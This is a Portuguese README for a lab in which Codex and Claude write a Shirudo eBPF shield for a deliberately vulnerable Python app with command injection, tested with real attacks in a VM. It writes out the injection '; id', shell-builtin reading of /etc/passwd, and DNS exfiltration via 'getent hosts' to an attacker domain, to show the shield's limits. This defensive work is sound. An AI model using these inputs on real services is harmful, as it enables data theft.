# shirudo-lab

Pus o Codex a escrever um escudo para o kernel Linux e testei-o com um ataque a sério.
Este repositório é esse lab: a app vulnerável, o prompt, as três versões do Codex, a versão
final e os resultados de cada volta. Dá para repetires tudo num portátil com Windows.

> ⚠️ A app em `target/` é vulnerável de propósito. Só a corras dentro da VM de teste.

## Índice

1. [Primeiro, o que é o Shirudo](#1-primeiro-o-que-é-o-shirudo)
2. [O que quis testar](#2-o-que-quis-testar)
3. [O que aconteceu, em resumo](#3-o-que-aconteceu-em-resumo)
4. [O que precisas para repetir](#4-o-que-precisas-para-repetir)
5. [Montar o ambiente](#5-montar-o-ambiente)
6. [Correr o lab](#6-correr-o-lab)
7. [Como o Codex entrou nisto](#7-como-o-codex-entrou-nisto)
8. [O que o escudo não faz](#8-o-que-o-escudo-não-faz)
9. [Pedras no caminho](#9-pedras-no-caminho)
10. [Limpar tudo](#10-limpar-tudo)
11. [O que há em cada pasta](#11-o-que-há-em-cada-pasta)
12. [Referências](#12-referências)

---

## 1. Primeiro, o que é o Shirudo

Imagina que sai uma vulnerabilidade num serviço que tens em produção e o patch só chega daqui
a duas semanas. O que fazes entretanto?

O Shirudo, que a Cisco e a OpenAI publicaram em código aberto em Novembro de 2026, propõe uma
resposta: carregas no kernel um pequeno programa eBPF, a que eles chamam *upatch* (nos
artigos aparece como "escudo"), que fecha o caminho do exploit. Quando o patch a sério chega,
tiras o escudo.

O que o distingue de outras ferramentas eBPF:

- **Tudo é assinado.** O kernel só aceita escudos assinados com uma chave em que confia.
  Nem o root consegue carregar outra coisa.
- **Tudo fica medido no TPM.** Fica registado o que foi carregado, e dá para o provar
  a outra máquina.
- **A ideia é que seja uma IA a escrever o escudo.** Um agente como o Codex lê a
  vulnerabilidade, escreve o programa, e uma pessoa revê-o antes de o assinar.

Foi esta última parte que me fez querer testá-lo.

## 2. O que quis testar

Não queria só ver um "bloqueado" no ecrã. Queria responder a três perguntas:

1. Se eu der ao Codex uma app vulnerável, ele escreve um escudo que funciona?
2. O escudo bloqueia o ataque sem partir o uso normal da app?
3. O que é que o escudo *não* consegue bloquear?

A app é minha e muito simples: um servidor HTTP em Python com um endpoint `/lookup` que passa
o que recebe para a shell, para correr `getent hosts`. Command injection de manual.

Tem uma armadilha de propósito. A app *precisa* da shell e do `getent` para funcionar, por
isso o escudo não pode simplesmente proibi-los. Queria ver se o Codex dava por isso.

## 3. O que aconteceu, em resumo

Foram precisas cinco voltas:

| Volta | Quem | O que aconteceu |
|---|---|---|
| 1 | Codex | Compilou. O verificador do kernel recusou: um ponteiro que podia ser nulo. |
| 2 | Codex | Recusado outra vez: um hook marcado como *sleepable* que não o pode ser. |
| 3 | Codex | **Carregou.** Assinado, verificado, medido no TPM. E **não bloqueava nada**. |
| 4 | Claude | Corrigido o reconhecimento da app e retiradas regras que a partiriam. |
| 5 | Claude | Os testes apanharam um falso positivo no DNS. Corrigido. |

A volta 3 foi a que mais me ensinou. O escudo passava em todas as verificações formais e,
mesmo assim, o ataque `; id` corria como se ele não existisse. A assinatura prova quem
construiu o escudo, e o verificador prova que ele não rebenta o kernel. Nenhum dos dois prova
que ele faz o que devia. Só o ataque verdadeiro mostrou o problema.

O resultado final, na VM:

| Teste | Sem escudo | Com escudo |
|---|---|---|
| Uso normal (`/health`, `/lookup`, DNS) | OK | OK |
| Ataque `; id` | passou | **bloqueado** |
| Escrever ficheiros só com a shell | passou | **bloqueado** |
| Ler dados com o `getent` | passou | passou |
| Ler ficheiros com builtins da shell | passou | passou |

Latência: igual. `/health` a 0,37 ms com e sem escudo, em 300 pedidos.

Os dois que continuam a passar não são um erro, são o limite real deste tipo de defesa.
Explico na [secção 8](#8-o-que-o-escudo-não-faz).

## 4. O que precisas para repetir

O Shirudo **não corre em Docker**, e foi a primeira coisa que descobri. Precisa de um kernel
muito específico: bpf-next com loader assinado, BPF LSM, BTF e TPM 2.0. O projecto traz uma VM
de teste com tudo isso, e é lá dentro que o lab corre.

Eu fiz tudo assim:

- Windows 11, com **7 GB de RAM** no total (dá, mas à justa)
- **WSL2 com Ubuntu 26.04**. O 24.04 não serve, porque o Shirudo precisa do OpenSSL 3.5 e o
  24.04 traz o 3.0.
- KVM a funcionar dentro do WSL (no Windows 11 costuma vir activo)
- Uns 15 GB livres em disco

Se tiveres Linux nativo com KVM, melhor ainda: saltas a parte do WSL.

## 5. Montar o ambiente

**No PowerShell do Windows:**

```powershell
wsl --install Ubuntu-26.04
```

Cria o teu utilizador quando ele pedir. Depois dá mais memória ao WSL: copia
[`setup/wslconfig.example`](setup/wslconfig.example) para `C:\Users\<tu>\.wslconfig`, ajusta
à tua RAM e corre `wsl --shutdown`.

**Dentro do Ubuntu 26.04** (`wsl -d Ubuntu-26.04`):

```sh
git clone https://github.com/Kingzincx/shirudo-lab ~/shirudo-lab
cd ~/shirudo-lab
sh setup/install.sh
```

O script instala os pacotes, dá-te acesso ao KVM e ao Docker e pára. Isto é normal: as
permissões novas só contam depois de reentrares. Faz o que ele diz:

```powershell
wsl --terminate Ubuntu-26.04
```

```sh
cd ~/shirudo-lab && SKIP_APT=1 sh setup/install.sh
```

Desta vez ele clona o Shirudo, descarrega o kernel de teste e compila tudo. Demora uns
minutos. No fim, arranca a VM:

```sh
cd ~/shirudo-lab/shirudo
TEST_VM_MEMORY=2G make -C testing vm VM_NAME=lab
```

O `TEST_VM_MEMORY=2G` é por causa dos 7 GB do meu portátil: a VM pede 4 GB por omissão e não
cabia. Se tiveres mais RAM, podes tirá-lo.

Se aparecer `VM ready`, está feito.

## 6. Correr o lab

**No Ubuntu (fora da VM)**, compila o escudo e passa o lab para dentro da VM:

```sh
cd ~/shirudo-lab
sh scripts/host/build-upatch.sh
sh scripts/host/sync.sh
make -s -C shirudo/testing vm-ssh VM_NAME=lab
```

O último comando põe-te dentro da VM, como root. **Daqui para a frente estás na VM:**

```sh
cd /workspace/shirudo/lab

sh scripts/vm/start_app.sh                # arranca a app, sem escudo
python3 scripts/vm/verify.py antes        # tudo passa, incluindo os ataques

sh scripts/vm/demo-escudo.sh              # carrega o escudo e reinicia a app
python3 scripts/vm/verify.py depois       # agora vês o que é bloqueado

sh scripts/vm/repro.sh                    # só o ataque, para veres o "Permission denied"
sh scripts/vm/benchmark.sh depois 300     # latência com escudo
```

Um pormenor importante: o escudo reconhece a app **quando ela abre a porta 8080**. Se a app já
estiver a correr quando carregas o escudo, ele não a apanha. É por isso que o `demo-escudo.sh`
a reinicia.

Para sair da VM: `exit`.

## 7. Como o Codex entrou nisto

O repositório do Shirudo traz instruções próprias para agentes de IA:
[`.agents/skills/upatch/SKILL.md`](https://github.com/shirudo-dev/shirudo/blob/main/.agents/skills/upatch/SKILL.md).
É isso que ensina o Codex a escrever um escudo: usar CO-RE, preferir hooks LSM, explicar o
custo no README.

Abri a pasta do lab na app do Codex e colei o prompt que está em
[`prompts/codex.md`](prompts/codex.md). Descrevi a app, a vulnerabilidade, o modelo de ameaça
e o que tinha de continuar a funcionar, e pedi-lhe que me explicasse o plano antes de escrever
código.

O Codex não conseguia compilar nem testar no ambiente dele, por isso eu compilava, corria na
VM e levava-lhe os erros. Os erros de cada volta estão em [`results/voltas/`](results/voltas/).

À terceira volta o escudo carregou, mas não protegia nada. Nesse ponto passei para o Claude,
que fez as correcções finais. A última versão do Codex está guardada em
[`upatches/lab-sandbox/historico/`](upatches/lab-sandbox/historico/), e o que mudou, linha a
linha, está explicado no [README do escudo](upatches/lab-sandbox/README.md).

O que eu tiro disto: o Codex acertou na estrutura. Os hooks certos, a marca nos processos
filhos, a lista de binários permitidos e até as limitações, que ele próprio descreveu bem. Os
erros foram dos que só aparecem quando o código corre num kernel a sério. Sem um ciclo de
testes, a versão 3 teria parecido pronta.

## 8. O que o escudo não faz

Esta parte é a mais importante, por isso vou ser directo.

A app chama a shell para correr o `getent`. Para o kernel, o comando legítimo e o comando
injectado são exactamente a mesma coisa: `/bin/sh -c "..."`. O escudo tem de deixar a shell
correr, senão a app parte. E a partir do momento em que a shell corre, o atacante pode:

- **ler ficheiros só com comandos internos da shell**, como
  `while read l; do echo "$l"; done < /etc/passwd`, sem executar nada que o escudo veja;
- **usar o `getent`**, que é permitido, para ler dados (`getent passwd`);
- **tirar dados por DNS**, com `getent hosts <dados>.dominio-dele.com`, porque o DNS tem de
  funcionar para o uso normal.

O que o escudo garante é que o atacante não executa mais nada, não escreve ficheiros e não
abre ligações para fora. Já é muito, mas não substitui a correcção, que aqui é tirar o
`shell=True` da app.

A conclusão que eu tiro é que um escudo destes serve para ganhar tempo até ao patch. Não
serve para não fazer o patch.

## 9. Pedras no caminho

Coisas que me fizeram perder tempo, para não te acontecerem a ti:

- **"shirudo: image state: Permission denied", mesmo como root.** Dentro da VM, o `shirudo`
  que está no PATH não é o binário medido, e o próprio Shirudo recusa-o. Usa
  `/run/shirudo/runtime/usr/bin/shirudo`. Os scripts já o fazem.
- **O `make` falha com "missing prerequisite: libcrypto >= 3.5".** Estás no Ubuntu 24.04.
  Passa para o 26.04.
- **A VM não arranca por falta de memória.** Usa `TEST_VM_MEMORY=2G` e fecha programas
  pesados no Windows.
- **O que a VM escreve não aparece fora dela.** A pasta partilhada só funciona num sentido:
  do Linux para a VM. Para trazeres resultados, usa
  `make -s -C shirudo/testing vm-ssh VM_NAME=lab VM_SSH_COMMAND="cat /workspace/shirudo/lab/results/depois.txt"`.
- **O escudo carrega mas não bloqueia nada.** Arrancaste a app antes do escudo. Corre
  `sh scripts/vm/demo-escudo.sh`, que a reinicia.
- **Depois de reiniciar o PC, a VM desaparece.** É normal. Volta a correr o
  `make -C testing vm` da secção 5.

## 10. Limpar tudo

Dentro da VM:

```sh
sh /workspace/shirudo/lab/scripts/vm/demo-limpar.sh   # pára a app e remove o escudo
```

Deve aparecer `none`. Os escudos ficam guardados e voltam a carregar no arranque, por isso
remove-o sempre com a ordem assinada, como faz este script.

No Ubuntu:

```sh
cd ~/shirudo-lab/shirudo
make -C testing vm-stop VM_NAME=lab
make -C testing vm-clean VM_NAME=lab
```

Nada disto toca no kernel do teu PC. Tudo correu dentro da VM.

## 11. O que há em cada pasta

```
shirudo-lab/
├── target/app.py              a app vulnerável
├── upatches/lab-sandbox/
│   ├── lab_sandbox.bpf.c      o escudo final
│   ├── README.md              o que bloqueia, o que não bloqueia e o que mudou
│   └── historico/             a versão 3 do Codex, tal como ele a entregou
├── prompts/codex.md           o prompt que dei ao Codex
├── results/
│   ├── voltas/                os erros e resultados de cada volta
│   └── final/                 antes e depois, com a latência
├── scripts/
│   ├── host/                  correm no Ubuntu: compilar o escudo, passá-lo para a VM
│   └── vm/                    correm dentro da VM: app, ataque, testes, demo
└── setup/                     instalação e configuração do WSL
```

O código do Shirudo não está aqui. O `setup/install.sh` clona-o para `shirudo/`, que fica
fora do git.

## 12. Referências

**Shirudo**
- Repositório: <https://github.com/shirudo-dev/shirudo>
- Documentação: <https://docs.shirudo.dev/>
- Quickstart com a VM de teste: <https://docs.shirudo.dev/start/quickstart.html>
- Requisitos de sistema: <https://docs.shirudo.dev/operate/plan/system-requirements.html>
- Modelo de segurança: <https://docs.shirudo.dev/security/security-model.html>
- Exemplos de upatches: <https://docs.shirudo.dev/upatches/learn/examples.html>
- Instruções para agentes de IA: [`AGENTS.md`](https://github.com/shirudo-dev/shirudo/blob/main/AGENTS.md)
  e [skill `upatch`](https://github.com/shirudo-dev/shirudo/blob/main/.agents/skills/upatch/SKILL.md)

**Notícias do lançamento**
- The Register: <https://www.theregister.com/a/5311795>
- OODA Loop: <https://oodaloop.com/briefs/technology/cisco-and-openai-launch-shirudo-an-open-source-linux-runtime-using-ai-generated-ebpf-shields-against-cyberattacks/>
- matt.security, *Shirudo explained: what it covers and what it doesn't*: <https://www.matt.security/blog/shirudo-explained>

**eBPF e LSM**
- BPF LSM na documentação do kernel: <https://docs.kernel.org/bpf/prog_lsm.html>

**Ferramentas**
- Codex: <https://github.com/openai/codex>
